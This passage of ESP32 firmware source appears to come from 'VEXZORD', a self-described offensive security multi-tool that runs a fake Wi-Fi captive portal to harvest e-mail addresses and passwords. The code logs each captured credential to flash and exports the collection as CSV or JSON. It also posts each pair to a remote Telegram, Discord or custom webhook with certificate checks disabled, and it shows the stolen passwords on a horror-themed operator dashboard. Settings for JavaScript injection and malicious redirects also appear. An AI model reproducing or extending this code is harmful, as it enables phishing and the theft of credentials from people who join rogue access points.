  if (!force && !skullLifeDirty) return;
  if (!force && millis() - skullLifeLastSave < 60000UL) return;
  prefs.begin("portal", false);
  prefs.putUInt("sk_sessions", skullLifeSessions);
  prefs.putUInt("sk_epochs",   skullLifeEpochs);
  prefs.putUInt("sk_hunt_s",   skullLifeHuntingSec);
  prefs.putUInt("sk_bored_s",  skullLifeBoredSec);
  prefs.putInt("sk_best",      skullLifeBest);
  prefs.end();
  skullLifeDirty = false;
  skullLifeLastSave = millis();
}

// Called once from setup(), after loadSettings() restored the counters:
// this boot is a new session in the skull's life.
void skullLifeBeginSession() {
  skullLifeSessions++;
  skullSessionCapBase = capcount;
  skullLifeLastEpoch = skullEpoch();
  skullLifeLastTick = millis();
  skullLifeLoaded = true;
  skullLifeDirty = true;
  skullLifeSave(true);
}

// 1 Hz bookkeeping from loop(): cheap, no radio work, NVS write throttled.
void skullLifeTick() {
  if (!skullLifeLoaded) return;
  unsigned long now = millis();
  if (now - skullLifeLastTick < 1000UL) return;
  uint32_t elapsed = (uint32_t)((now - skullLifeLastTick) / 1000UL);
  skullLifeLastTick += (unsigned long)elapsed * 1000UL;
  if (elapsed > 10) elapsed = 10;  // a blocking tool held the loop: don't
                                   // credit a long gap to one mood
  int score = skullActivityScore();
  if (score > skullLifeBest) skullLifeBest = score;
  if (score >= 35) skullLifeHuntingSec += elapsed;
  else             skullLifeBoredSec   += elapsed;
  int epoch = skullEpoch();
  if (epoch > skullLifeLastEpoch) {
    skullLifeEpochs += (uint32_t)(epoch - skullLifeLastEpoch);
    skullLifeLastEpoch = epoch;
  }
  skullLifeDirty = true;
  skullLifeSave();
}

// -------- Capture ring buffer --------

// Replace tab/newline so each field stays on a single flash log line.
static String sanitizeField(String s) {
  s.replace("\t", " ");
  s.replace("\r", " ");
  s.replace("\n", " ");
  return s;
}

// Persist the lifetime counter to NVS so it survives a reboot / dead battery.
// Batched: only writes when the counter changed AND at least 60 s elapsed (or
// every 10 new captures), so the NVS flash isn't worn by rapid-fire submissions.
int           lifetimeLast  = 0;
unsigned long lifetimeTimer = 0;
void saveLifetime(bool force = false) {
  if (!force && capcount == lifetimeLast) return;
  bool enough = (capcount - lifetimeLast >= 10) || (millis() - lifetimeTimer >= 60000);
  if (!force && !enough) return;
  prefs.begin("portal", false);
  prefs.putInt("lifetime", capcount);
  prefs.end();
  lifetimeLast  = capcount;
  lifetimeTimer = millis();
}

// Keep the append-only history bounded: when it grows past CAP_FILE_MAX, rewrite
// it with only the newest CAP_KEEP lines (streamed via a temp file, so it uses
// almost no RAM). The CSV/JSON exports then stay bounded too.
void compactCaptureLog() {
  File f = LittleFS.open(CAP_FILE, FILE_READ);
  if (!f) return;
  int total = 0;
  while (f.available()) { f.readStringUntil('\n'); total++; }
  f.close();
  int skip = total - CAP_KEEP;
  if (skip <= 0) return;                        // already small enough

  File in  = LittleFS.open(CAP_FILE, FILE_READ);
  File out = LittleFS.open(CAP_TMP, FILE_WRITE);
  if (!in || !out) { if (in) in.close(); if (out) out.close(); return; }
  int n = 0;
  while (in.available()) {
    String line = in.readStringUntil('\n');
    if (n++ < skip) continue;                   // drop the oldest `skip` lines
    out.print(line); out.print('\n');
  }
  in.close();
  out.close();
  LittleFS.remove(CAP_FILE);
  LittleFS.rename(CAP_TMP, CAP_FILE);           // temp becomes the new log
}

// Append one capture to the flash history file (append-only log on LittleFS).
void persistCapture(const String &email, const String &pass, unsigned long ts) {
  File f = LittleFS.open(CAP_FILE, FILE_APPEND);
  if (!f) return;  // out of space / FS error: carry on RAM-only
  f.print(ts); f.print('\t');
  f.print(sanitizeField(email)); f.print('\t');
  f.print(sanitizeField(pass)); f.print('\n');
  size_t sz = f.size();
  f.close();
  if (sz >= CAP_FILE_MAX) compactCaptureLog();  // rotate once the log gets big
}

// Store one capture: RAM ring (newest 50, for the live LCD + dashboard) AND the
// flash history file (everything, survives power loss). Bumps the counters.
void addCapture(const String &email, const String &pass) {
  unsigned long ts = millis();
  captures[capNext].email = email;
  captures[capNext].pass  = pass;
  captures[capNext].ts    = ts;
  capNext = (capNext + 1) % MAX_CAPTURES;
  if (storedCount < MAX_CAPTURES) storedCount++;
  capcount++;
  persistCapture(email, pass, ts);  // keep the full history on flash
  saveLifetime();                   // keep the lifetime count across reboots
  logEvent(EV_CAPTURE, email);      // timeline: a fresh soul, uptime-stamped
  webhookPost(email, pass);         // exfil to remote webhook (no-op if disabled)
}

// Ring index of the i-th newest entry (0 = most recent).
int capIdx(int i) {
  return (capNext - 1 - i + MAX_CAPTURES * 2) % MAX_CAPTURES;
}

// Count distinct (case-insensitive) e-mail addresses currently stored.
int uniqueEmails() {
  int u = 0;
  for (int i = 0; i < storedCount; i++) {
    String a = captures[capIdx(i)].email; a.toLowerCase();
    bool seen = false;
    for (int j = 0; j < i; j++) {
      String b = captures[capIdx(j)].email; b.toLowerCase();
      if (a == b) { seen = true; break; }
    }
    if (!seen) u++;
  }
  return u;
}

// Wipe all stored captures: the RAM ring AND the flash history file. Keeps the
// lifetime counter unless asked to reset it.
void clearCaptures(bool resetLifetime) {
  for (int i = 0; i < MAX_CAPTURES; i++) { captures[i].email = ""; captures[i].pass = ""; captures[i].ts = 0; }
  storedCount = 0;
  capNext = 0;
  LittleFS.remove(CAP_FILE);                       // drop the persisted history too
  LittleFS.remove(PCAP_FILE);                      // and any captured handshake
  logEvent(EV_PURGE, "all souls purged");          // timeline: the crypt was emptied
  if (resetLifetime) { capcount = 0; saveLifetime(true); }
}

// Reload the newest captures from the flash history file into the RAM ring on
// boot, so a reboot / dead battery doesn't lose what was collected. The ring
// keeps only the newest MAX_CAPTURES for the live view; the full history stays
// in the file and is what the CSV/JSON exports stream.
void loadCapturesFromFlash() {
  storedCount = 0;
  capNext = 0;
  File f = LittleFS.open(CAP_FILE, FILE_READ);
  if (!f) return;
  while (f.available()) {
    String line = f.readStringUntil('\n');
    line.trim();
    if (line.length() == 0) continue;
    int t1 = line.indexOf('\t');
    int t2 = line.indexOf('\t', t1 + 1);
    if (t1 < 0 || t2 < 0) continue;
    captures[capNext].ts    = strtoul(line.substring(0, t1).c_str(), NULL, 10);
    captures[capNext].email = line.substring(t1 + 1, t2);
    captures[capNext].pass  = line.substring(t2 + 1);
    capNext = (capNext + 1) % MAX_CAPTURES;   // wraps: keeps the newest 50
    if (storedCount < MAX_CAPTURES) storedCount++;
  }
  f.close();
}

// -------- STA uplink (AP+STA simultaneous mode) --------

void staConnect() {
  if (staSSID.length() == 0) return;
  WiFi.mode(WIFI_AP_STA);
  WiFi.begin(staSSID.c_str(), staPass.c_str());
  unsigned long t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 8000) {
    delay(250);
  }
  staConnected = (WiFi.status() == WL_CONNECTED);
}

void staDisconnect() {
  if (staConnected) {
    WiFi.disconnect(true);
    staConnected = false;
  }
  WiFi.mode(WIFI_AP);
}

unsigned long staLastCheck = 0;
void staCheck() {
  if (!webhookOn || staSSID.length() == 0 || !portalStarted) return;
  if ((millis() - staLastCheck) < 15000) return;
  staLastCheck = millis();
  bool up = (WiFi.status() == WL_CONNECTED);
  if (up) { staConnected = true; return; }
  if (staConnected) staConnected = false;
  WiFi.begin(staSSID.c_str(), staPass.c_str());
}

// -------- Webhook exfil (POST captures to Telegram / Discord / custom) --------

void webhookPost(const String &email, const String &pass) {
  if (!webhookOn || webhookUrl.length() == 0 || !staConnected) return;

  String safeEmail = email; safeEmail.replace("\\", "\\\\"); safeEmail.replace("\"", "\\\"");
  String safePass  = pass;  safePass.replace("\\", "\\\\");  safePass.replace("\"", "\\\"");
  String safeSsid  = cfgSsid; safeSsid.replace("\\", "\\\\"); safeSsid.replace("\"", "\\\"");
  String json = "{\"content\":\"";
  json += "\\ud83c\\udf1f **VEXZORD** \\u2014 new capture\\n";
  json += "**User:** " + safeEmail + "\\n";
  json += "**Pass:** " + safePass + "\\n";
  json += "**SSID:** " + safeSsid + "\\n";
  json += "**Uptime:** " + fmtUptime(millis()) + "\"}";

  WiFiClientSecure sc;
  WiFiClient       wc;
  HTTPClient http;
  if (webhookUrl.startsWith("https://")) {
    sc.setInsecure();
    http.begin(sc, webhookUrl);
  } else {
    http.begin(wc, webhookUrl);
  }
  http.addHeader("Content-Type", "application/json");
  http.POST(json);
  http.end();
}

// -------- Settings persistence (NVS) --------

void loadSettings() {
  prefs.begin("portal", true);  // read-only
  soundOn     = prefs.getBool("beep", true);
  laughOn     = prefs.getBool("laugh", true);
  ambientOn   = prefs.getBool("ambient", true);
  ledBlinkOn  = prefs.getBool("led", true);
  brightLevel = prefs.getUChar("bright", 2);
  screenRot   = prefs.getUChar("rot", 3);
  cfgSsid     = prefs.getString("ssid", SSID_NAME);
  adminUser   = prefs.getString("auser", ADMIN_USER_DEF);
  adminPass   = prefs.getString("apass", ADMIN_PASS_DEF);
  authOn      = prefs.getBool("auth", true);
  autoRefresh = prefs.getUChar("refresh", 15);
  portalTemplate = prefs.getUChar("ptpl", 0);
  spkVol      = prefs.getUChar("vol", 60);
  duckSsid    = prefs.getString("dssid", DUCK_SSID_DEF);
  duckPass    = prefs.getString("dpass", DUCK_PASS_DEF);
  duckAutorun = prefs.getBool("dauto", false);
  capcount    = prefs.getInt("lifetime", 0);  // lifetime count, restored across reboots
  staSSID     = prefs.getString("stassid", "");
  staPass     = prefs.getString("stapass", "");
  webhookUrl  = prefs.getString("whurl", "");
  webhookOn   = prefs.getBool("whon", false);
  macRandomize = prefs.getBool("macrand", false);
  smartPortal  = prefs.getBool("smartp", false);
  jsInject     = prefs.getBool("jsinj", false);
  evilRedirect = prefs.getBool("evilrdr", false);
  redirectUrl  = prefs.getString("rdrurl", "");
  skullLifeSessions   = prefs.getUInt("sk_sessions", 0);
  skullLifeEpochs     = prefs.getUInt("sk_epochs", 0);
  skullLifeHuntingSec = prefs.getUInt("sk_hunt_s", 0);
  skullLifeBoredSec   = prefs.getUInt("sk_bored_s", 0);
  skullLifeBest       = prefs.getInt("sk_best", 0);
  prefs.end();
  if (skullLifeBest < 0) skullLifeBest = 0;
  if (skullLifeBest > 100) skullLifeBest = 100;
  if (spkVol > 100) spkVol = 100;
  if (duckSsid.length() == 0) duckSsid = DUCK_SSID_DEF;
  if (duckPass.length() < 8)  duckPass = DUCK_PASS_DEF;   // WPA2 needs >=8 chars
  if (brightLevel > 2) brightLevel = 2;
  if (screenRot != 1 && screenRot != 3) screenRot = 3;
  if (autoRefresh > 120) autoRefresh = 120;
  if (portalTemplate >= PORTAL_TPL_COUNT) portalTemplate = 0;
  if (cfgSsid.length() == 0) cfgSsid = SSID_NAME;
  if (adminUser.length() == 0) adminUser = ADMIN_USER_DEF;
}

void saveSettings() {
  prefs.begin("portal", false);  // read-write
  prefs.putBool("beep", soundOn);
  prefs.putBool("laugh", laughOn);
  prefs.putBool("ambient", ambientOn);
  prefs.putBool("led", ledBlinkOn);
  prefs.putUChar("bright", brightLevel);
  prefs.putUChar("vol", spkVol);
  prefs.putUChar("rot", screenRot);
  prefs.putString("ssid", cfgSsid);
  prefs.putString("auser", adminUser);
  prefs.putString("apass", adminPass);
  prefs.putBool("auth", authOn);
  prefs.putUChar("refresh", autoRefresh);
  prefs.putUChar("ptpl", portalTemplate);
  prefs.putString("dssid", duckSsid);
  prefs.putString("dpass", duckPass);
  prefs.putBool("dauto", duckAutorun);
  prefs.putString("stassid", staSSID);
  prefs.putString("stapass", staPass);
  prefs.putString("whurl", webhookUrl);
  prefs.putBool("whon", webhookOn);
  prefs.putBool("macrand", macRandomize);
  prefs.putBool("smartp", smartPortal);
  prefs.putBool("jsinj", jsInject);
  prefs.putBool("evilrdr", evilRedirect);
  prefs.putString("rdrurl", redirectUrl);
  prefs.end();
}

// -------- Web helpers --------

// Gate the operator-only endpoints behind HTTP Basic Auth when enabled.
bool requireAuth() {
  if (!authOn) return true;
  if (!webServer.authenticate(adminUser.c_str(), adminPass.c_str())) {
    webServer.requestAuthentication(BASIC_AUTH, "VEXZORD", "Login required");
    return false;
  }
  return true;
}

// Escape a value for safe use inside an HTML attribute (e.g. form values).
String attrEsc(String s) {
  s.replace("&", "&amp;");
  s.replace("\"", "&quot;");
  s.replace("<", "&lt;");
  s.replace(">", "&gt;");
  return s;
}

// Escape one field for CSV (RFC-4180: wrap in quotes, double internal quotes).
String csvField(String s) {
  s.replace("\"", "\"\"");
  return "\"" + s + "\"";
}

// Escape one string for embedding in JSON.
String jsonStr(String s) {
  s.replace("\\", "\\\\");
  s.replace("\"", "\\\"");
  s.replace("\n", "\\n");
  s.replace("\r", "");
  return "\"" + s + "\"";
}

// Stream the FULL capture history (from the flash file, oldest first) as CSV.
// Streamed chunk-by-chunk so a large history never has to fit in RAM at once.
void sendCsvExport() {
  webServer.setContentLength(CONTENT_LENGTH_UNKNOWN);
  webServer.sendHeader("Content-Disposition", "attachment; filename=captures.csv");
  webServer.send(HTTP_CODE, "text/csv", "");
  webServer.sendContent("index,email,password,uptime,ms\r\n");
  File f = LittleFS.open(CAP_FILE, FILE_READ);
  if (f) {
    int idx = 0;
    while (f.available()) {
      String line = f.readStringUntil('\n');
      line.trim();
      if (line.length() == 0) continue;
      int t1 = line.indexOf('\t');
      int t2 = line.indexOf('\t', t1 + 1);
      if (t1 < 0 || t2 < 0) continue;
      String ts = line.substring(0, t1);
      String email = line.substring(t1 + 1, t2);
      String pass = line.substring(t2 + 1);
      idx++;
      webServer.sendContent(String(idx) + "," + csvField(email) + "," + csvField(pass) +
        "," + csvField(fmtUptime(strtoul(ts.c_str(), NULL, 10))) + "," + ts + "\r\n");
    }
    f.close();
  }
  webServer.sendContent("");  // terminate the chunked response
}

// Stream the FULL capture history (from the flash file, oldest first) as JSON.
void sendJsonExport() {
  webServer.setContentLength(CONTENT_LENGTH_UNKNOWN);
  webServer.sendHeader("Content-Disposition", "attachment; filename=captures.json");
  webServer.send(HTTP_CODE, "application/json", "");
  webServer.sendContent("{\"ssid\":" + jsonStr(cfgSsid) +
    ",\"stored\":" + String(storedCount) +
    ",\"lifetime\":" + String(capcount) +
    ",\"uptime_ms\":" + String(millis()) +
    ",\"captures\":[");
  File f = LittleFS.open(CAP_FILE, FILE_READ);
  bool first = true;
  if (f) {
    while (f.available()) {
      String line = f.readStringUntil('\n');
      line.trim();
      if (line.length() == 0) continue;
      int t1 = line.indexOf('\t');
      int t2 = line.indexOf('\t', t1 + 1);
      if (t1 < 0 || t2 < 0) continue;
      String ts = line.substring(0, t1);
      String email = line.substring(t1 + 1, t2);
      String pass = line.substring(t2 + 1);
      webServer.sendContent(String(first ? "" : ",") +
        "{\"email\":" + jsonStr(email) + ",\"password\":" + jsonStr(pass) +
        ",\"ms\":" + ts + "}");
      first = false;
    }
    f.close();
  }
  webServer.sendContent("]}");
}

String footer() {
  return
    "</div><div class=q><a>&#169; All rights reserved.</a></div>";
}
 
String header(String t) {
  String a = cfgSsid;
  String CSS = "article { background: #f2f2f2; padding: 1.3em; }"
               "body { color: #333; font-family: Century Gothic, sans-serif; font-size: 18px; line-height: 24px; margin: 0; padding: 0; }"
               "div { padding: 0.5em; }"
               "h1 { margin: 0.5em 0 0 0; padding: 0.5em; }"
               "input { width: 100%; padding: 9px 10px; margin: 8px 0; box-sizing: border-box; border-radius: 0; border: 1px solid #555555; }"
               "label { color: #333; display: block; font-style: italic; font-weight: bold; }"
               "nav { background: #0066ff; color: #fff; display: block; font-size: 1.3em; padding: 1em; }"
               "nav b { display: block; font-size: 1.5em; margin-bottom: 0.5em; } "
               "textarea { width: 100%; }";
  String h = "<!DOCTYPE html><html>"
             "<head><title>" + a + " :: " + t + "</title>"
             "<meta name=viewport content=\"width=device-width,initial-scale=1\">"
             "<style>" + CSS + "</style></head>"
             "<body><nav><b>" + a + "</b> " + SUBTITLE + "</nav><div><h1>" + t + "</h1></div><div>";
  return h;
}
 
String creds() {
  String css =
    ":root{--bg:#080304;--card:#110a0b;--line:#3a1c1e;--txt:#ddd5d5;--mut:#8a7070;--blood:#960a0c;--eye:#ff2420;--bone:#d4c5a9;--ok:#30a36c}"

    "@keyframes drip{0%{height:0;opacity:.9}60%{height:28px;opacity:.8}100%{height:35px;opacity:0}}"
    "@keyframes pulse{0%,100%{opacity:1;text-shadow:0 0 8px #ff2420}50%{opacity:.6;text-shadow:0 0 2px #ff2420}}"
    "@keyframes heartbeat{0%,100%{transform:scale(1)}15%{transform:scale(1.08)}30%{transform:scale(1)}45%{transform:scale(1.12)}70%{transform:scale(1)}}"
    "@keyframes flicker{0%,100%{opacity:1}92%{opacity:1}93%{opacity:.15}94%{opacity:.9}95%{opacity:.2}96%{opacity:1}}"
    "@keyframes glitch{0%{text-shadow:2px 0 #ff2420,-2px 0 #3a0607}25%{text-shadow:-1px -1px #ff2420,1px 1px #460808}50%{text-shadow:1px 1px #ff2420,-1px 0 #3a0607}100%{text-shadow:0 0 10px #ff2420,0 0 30px rgba(150,10,12,.6)}}"
    "@keyframes bloodFill{0%{width:0}100%{width:100%}}"
    "@keyframes fadeUp{0%{opacity:0;transform:translateY(12px)}100%{opacity:1;transform:translateY(0)}}"
    "@keyframes scanline{0%{top:-100%}100%{top:200%}}"
    "@keyframes laugh{0%,100%{transform:scale(1) rotate(0)}8%{transform:scale(1.3) rotate(-8deg)}16%{transform:scale(1.25) rotate(6deg)}24%{transform:scale(1.3) rotate(-6deg)}32%{transform:scale(1.2) rotate(5deg)}40%{transform:scale(1.25) rotate(-4deg)}50%{transform:scale(1.15) rotate(3deg)}60%{transform:scale(1.1) rotate(-2deg)}75%{transform:scale(1.05) rotate(1deg)}}"

    "*{box-sizing:border-box;margin:0;padding:0}"
    "body{background:var(--bg);color:var(--txt);font-family:'Courier New',Consolas,monospace;line-height:1.5;min-height:100vh;"
    "background-image:radial-gradient(ellipse at 50% 0%,rgba(150,10,12,.1) 0%,transparent 50%),radial-gradient(ellipse at 50% 100%,rgba(80,5,8,.08) 0%,transparent 50%)}"

    ".top{background:linear-gradient(180deg,#0d0203 0%,#1a0304 20%,#3a0607 50%,#6e0a0a 80%,#960a0c 100%);"
    "padding:30px 20px 22px;position:relative;text-align:center;border-bottom:4px solid #960a0c;overflow:visible}"
    ".top::after{content:'';position:absolute;left:0;right:0;top:100%;height:22px;z-index:5;"
    "background:radial-gradient(8px 20px at 10px 0,#9e0f0f 58%,transparent 60%) repeat-x;background-size:38px 22px;"
    "filter:drop-shadow(0 4px 8px rgba(150,10,12,.7))}"
    ".top::before{content:'';position:absolute;left:0;right:0;bottom:0;height:1px;"
    "background:linear-gradient(90deg,transparent,#ff2420,transparent);box-shadow:0 0 12px #ff2420,0 0 25px rgba(255,36,32,.3)}"
    ".top h1{font-size:36px;letter-spacing:10px;font-weight:900;text-transform:uppercase;"
    "animation:glitch 3s infinite;color:#ff2420;"
    "text-shadow:0 0 10px #ff2420,0 0 30px rgba(150,10,12,.8),0 0 60px rgba(150,10,12,.4),0 2px 0 #3a0607;margin:0}"
    ".skull{font-size:30px;margin-bottom:6px;animation:heartbeat 2s infinite;display:inline-block;cursor:pointer;transition:filter .3s}"
    ".skull:hover{filter:drop-shadow(0 0 12px #ff2420)}"
    ".skull.laughing{animation:laugh 1.6s ease-out!important;filter:drop-shadow(0 0 20px #ff2420) drop-shadow(0 0 40px rgba(150,10,12,.6))}"
    ".top p{margin:8px 0 0;color:#6a4040;font-size:10px;letter-spacing:4px;text-transform:uppercase}"

    ".drips{position:absolute;left:0;right:0;top:100%;height:60px;z-index:4;pointer-events:none}"
    ".drip{position:absolute;top:20px;width:3px;background:linear-gradient(180deg,#b11212,#6e0a0a 60%,#3a0607);border-radius:0 0 50% 50%;animation:drip 4s ease-in infinite}"
    ".drip:nth-child(1){left:7%;animation-delay:0s;animation-duration:3.5s}"
    ".drip:nth-child(2){left:18%;animation-delay:1.4s;animation-duration:4.2s}"
    ".drip:nth-child(3){left:35%;animation-delay:.5s;animation-duration:3.8s}"
    ".drip:nth-child(4){left:48%;animation-delay:2.2s;animation-duration:4.6s}"
    ".drip:nth-child(5){left:62%;animation-delay:.8s;animation-duration:3.3s}"
    ".drip:nth-child(6){left:75%;animation-delay:1.9s;animation-duration:5s}"
    ".drip:nth-child(7){left:88%;animation-delay:2.6s;animation-duration:3.7s}"
    ".drip:nth-child(8){left:53%;animation-delay:1.1s;animation-duration:4.9s}"

    ".wrap{max-width:960px;margin:0 auto;padding:34px 16px 16px}"
    ".grid{display:grid;grid-template-columns:1fr 1fr;gap:16px;margin:0 0 16px}@media(max-width:700px){.grid{grid-template-columns:1fr}}"

    ".stats{display:flex;gap:12px;flex-wrap:wrap;margin:0 0 20px}"
    ".tile{flex:1;min-width:85px;background:var(--card);border:1px solid var(--line);border-left:3px solid var(--blood);"
    "border-radius:2px 10px 10px 2px;padding:12px 14px;text-align:center;position:relative;"
    "animation:fadeUp .6s ease-out both;box-shadow:inset 0 0 20px rgba(0,0,0,.3)}"
    ".tile:nth-child(1){animation-delay:.05s}.tile:nth-child(2){animation-delay:.1s}"
    ".tile:nth-child(3){animation-delay:.15s}.tile:nth-child(4){animation-delay:.2s}"
    ".tile:nth-child(5){animation-delay:.25s}.tile:nth-child(6){animation-delay:.3s}"
    ".tile .k{color:var(--mut);font-size:9px;text-transform:uppercase;letter-spacing:2px;font-weight:700}"
    ".tile .v{font-size:22px;font-weight:700;margin-top:2px;color:var(--txt)}"
    ".tile .v.accent{color:#ff2420;text-shadow:0 0 8px rgba(255,36,32,.5);animation:pulse 2s infinite}"

    ".card{background:var(--card);border:1px solid var(--line);border-left:3px solid var(--blood);"
    "border-radius:2px 12px 12px 2px;padding:16px 18px;position:relative;"
    "box-shadow:inset 0 0 30px rgba(0,0,0,.4),0 2px 12px rgba(0,0,0,.5);"
    "animation:fadeUp .5s ease-out both;transition:border-color .3s,box-shadow .3s}"
    ".card:hover{border-color:var(--eye);box-shadow:inset 0 0 30px rgba(0,0,0,.4),0 0 18px rgba(150,10,12,.35)}"
    ".card::before{content:'';position:absolute;top:0;left:3px;right:0;height:1px;background:linear-gradient(90deg,var(--blood),transparent 70%)}"
    ".card::after{content:'';position:absolute;top:0;right:12px;width:2px;height:0;background:linear-gradient(180deg,#b11212,transparent);"
    "border-radius:0 0 50% 50%;animation:drip 6s ease-in infinite;animation-delay:1s}"
    ".card h2{margin:0 0 12px;font-size:12px;text-transform:uppercase;letter-spacing:2.5px;"
    "color:#ff8a8a;border-bottom:1px solid var(--line);padding:0 0 8px;"
    "text-shadow:0 0 8px rgba(255,36,32,.3)}"
    ".row{display:flex;justify-content:space-between;padding:5px 0;font-size:12px;border-bottom:1px solid rgba(58,28,30,.25)}"
    ".row:last-child{border-bottom:none}"
    ".row .l{color:var(--mut);letter-spacing:.3px}.row .r{font-weight:700;letter-spacing:.5px}"
    ".on{color:#30a36c;text-shadow:0 0 6px rgba(48,163,108,.4);animation:pulse 2.5s infinite}"
    ".off{color:#ff6b6b;text-shadow:0 0 4px rgba(255,107,107,.2)}"
    ".warn{color:#ffa94d;animation:flicker 4s infinite}"

    ".bsep{height:3px;margin:16px 0;background:linear-gradient(90deg,transparent,var(--blood) 15%,var(--eye) 50%,var(--blood) 85%,transparent);"
    "border-radius:2px;box-shadow:0 0 10px rgba(150,10,12,.5);opacity:.5}"

    ".bar{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0 20px}"
    ".btn{display:inline-block;padding:8px 14px;border-radius:4px;border:1px solid var(--line);"
    "background:var(--card);color:var(--txt);text-decoration:none;font-size:11px;font-family:inherit;"
    "cursor:pointer;letter-spacing:.8px;text-transform:uppercase;transition:all .2s}"
    ".btn:hover{border-color:var(--eye);box-shadow:0 0 12px rgba(150,10,12,.4);color:#ff8a8a}"
    ".btn.primary{background:linear-gradient(135deg,#4a0606,#960a0c);border-color:#b11212;color:#fff;"
    "text-shadow:0 0 4px rgba(255,36,32,.5)}"
    ".btn.primary:hover{background:linear-gradient(135deg,#6e0a0a,#b11212);box-shadow:0 0 18px rgba(150,10,12,.6)}"
    ".btn.danger{border-color:var(--blood);color:#ff6b6b;background:rgba(150,10,12,.08)}"
    ".btn.danger:hover{background:var(--blood);color:#fff;box-shadow:0 0 18px rgba(255,36,32,.5)}"
    ".btn.sm{padding:5px 10px;font-size:10px}"

    "table{width:100%;border-collapse:collapse;background:var(--card);border:1px solid var(--line);"
    "border-radius:6px;overflow:hidden;box-shadow:0 2px 12px rgba(0,0,0,.4)}"
    "thead th{background:#0a0304;color:#ff8a8a;text-align:left;font-size:10px;text-transform:uppercase;"
    "letter-spacing:1.5px;padding:10px 12px;border-bottom:2px solid var(--blood)}"
    "tbody td{padding:9px 12px;border-bottom:1px solid rgba(58,28,30,.3);vertical-align:top;word-break:break-word;font-size:12px}"
    "tbody tr:last-child td{border-bottom:none}"
    "tbody tr:nth-child(even){background:rgba(150,10,12,.03)}"
    "tbody tr:hover{background:rgba(150,10,12,.08)}"
    ".idx{color:var(--mut);width:36px}"
    ".pass code{background:#0a0304;border:1px solid #3a1c1e;border-radius:3px;padding:2px 6px;"
    "color:#7ee2b8;font-family:inherit;font-size:11px;text-shadow:0 0 4px rgba(126,226,184,.2)}"
    ".time{color:var(--mut);white-space:nowrap}"
    ".empty{background:var(--card);border:1px dashed var(--line);border-radius:6px;padding:30px 20px;"
    "text-align:center;color:var(--mut);font-size:12px;letter-spacing:.5px}"
    ".note{color:var(--mut);font-size:10px;margin:10px 0 20px;text-align:center;letter-spacing:.5px}"
    ".filter{width:100%;padding:8px 12px;margin:0 0 10px;border-radius:4px;border:1px solid var(--line);"
    "background:#0a0304;color:var(--txt);font-size:12px;font-family:inherit}"
    ".filter:focus{outline:none;border-color:var(--blood);box-shadow:0 0 10px rgba(150,10,12,.4)}"

    "#nlog{max-height:200px;overflow-y:auto;font-family:inherit;font-size:11px;background:#0a0304;"
    "border:1px solid var(--line);border-radius:4px;padding:8px;margin:6px 0 0;color:var(--mut)}"
    ".ntbl{width:100%;font-size:11px;border-collapse:collapse}"
    ".ntbl td{padding:3px 6px;border-bottom:1px solid rgba(58,28,30,.3)}"

    ".blood-pool{height:4px;margin:24px 0 8px;background:linear-gradient(90deg,transparent 5%,#4a0606 15%,#960a0c 50%,#4a0606 85%,transparent 95%);"
    "border-radius:50%;box-shadow:0 0 12px rgba(150,10,12,.5);animation:bloodFill 2s ease-out}"
    ".footer{text-align:center;padding:8px 0 16px;color:#3a1c1e;font-size:9px;letter-spacing:3px;text-transform:uppercase}"

    "::-webkit-scrollbar{width:5px}::-webkit-scrollbar-track{background:var(--bg)}"
    "::-webkit-scrollbar-thumb{background:#3a1c1e;border-radius:3px}::-webkit-scrollbar-thumb:hover{background:var(--blood)}"
    "@media (prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important;scroll-behavior:auto!important}}";

  int clients = WiFi.softAPgetStationNum();
  int bat = getBatteryPct();
  size_t fsUsed = LittleFS.usedBytes();
  size_t fsTot  = LittleFS.totalBytes();
  String fsStr = fsTot ? (String((unsigned long)(fsUsed / 1024)) + "/" + String((unsigned long)(fsTot / 1024)) + "KB") : "n/a";

  String capBody;
  if (storedCount == 0) {
    capBody = "<div class=\"empty\">&#128128; No souls captured yet. Deploy your portal.</div>";
  } else {
    String rows;
    for (int i = 0; i < storedCount; i++) {
      Capture &c = captures[capIdx(i)];
      rows += "<tr><td class=\"idx\">" + String(storedCount - i) + "</td>"
              "<td>" + attrEsc(c.email) + "</td>"
              "<td class=\"pass\"><code>" + attrEsc(c.pass) + "</code></td>"
              "<td class=\"time\">" + fmtUptime(c.ts) + "</td></tr>";
    }
    capBody = "<input id=\"f\" class=\"filter\" placeholder=\"&#128269; Filter captured souls...\" oninput=\"flt()\">"
              "<table id=\"t\"><thead><tr><th class=\"idx\">#</th><th>Identity</th><th>Secret</th>"
              "<th class=\"time\">Captured</th></tr></thead><tbody>" + rows + "</tbody></table>"
              "<script>function flt(){var q=document.getElementById('f').value.toLowerCase();"
              "document.querySelectorAll('#t tbody tr').forEach(function(x){"
              "x.style.display=x.innerText.toLowerCase().indexOf(q)<0?'none':'';});}</script>";
  }

  String refreshMeta = autoRefresh > 0
    ? "<meta http-equiv=\"refresh\" content=\"" + String(autoRefresh) + "\">" : "";

  return
    "<!DOCTYPE html><html lang=\"en\"><head>"
    "<meta charset=\"UTF-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">"
    + refreshMeta +
    "<title>VEXZORD</title><style>" + css + "</style></head><body>"

    "<div class=\"top\">"
    "<div class=\"skull\" id=\"sk\" onclick=\"skullLaugh()\">&#128128;</div>"
    "<h1>VEXZORD</h1>"
    "<p>&#9760; offensive security multi-tool &#9760;</p>"
    "<div class=\"drips\">"
    "<div class=\"drip\"></div><div class=\"drip\"></div><div class=\"drip\"></div><div class=\"drip\"></div>"
    "<div class=\"drip\"></div><div class=\"drip\"></div><div class=\"drip\"></div><div class=\"drip\"></div>"
    "</div>"
    "</div>"
    "<div class=\"wrap\">"

    "<div class=\"stats\">"
    "<div class=\"tile\"><div class=\"k\">&#128128; Souls</div><div class=\"v accent\">" + String(capcount) + "</div></div>"
    "<div class=\"tile\"><div class=\"k\">&#9876; Stored</div><div class=\"v\">" + String(storedCount) + "</div></div>"
    "<div class=\"tile\"><div class=\"k\">&#128065; Clients</div><div class=\"v\">" + String(clients) + "</div></div>"
    "<div class=\"tile\"><div class=\"k\">&#9889; Battery</div><div class=\"v" + String(bat < 20 ? " off" : "") + "\">" + String(bat) + "%</div></div>"
    "<div class=\"tile\"><div class=\"k\">&#9201; Uptime</div><div class=\"v\">" + fmtUptime(millis()) + "</div></div>"
    "<div class=\"tile\"><div class=\"k\">&#129504; Heap</div><div class=\"v\">" + String(ESP.getFreeHeap() / 1024) + "K</div></div>"
    "</div>"

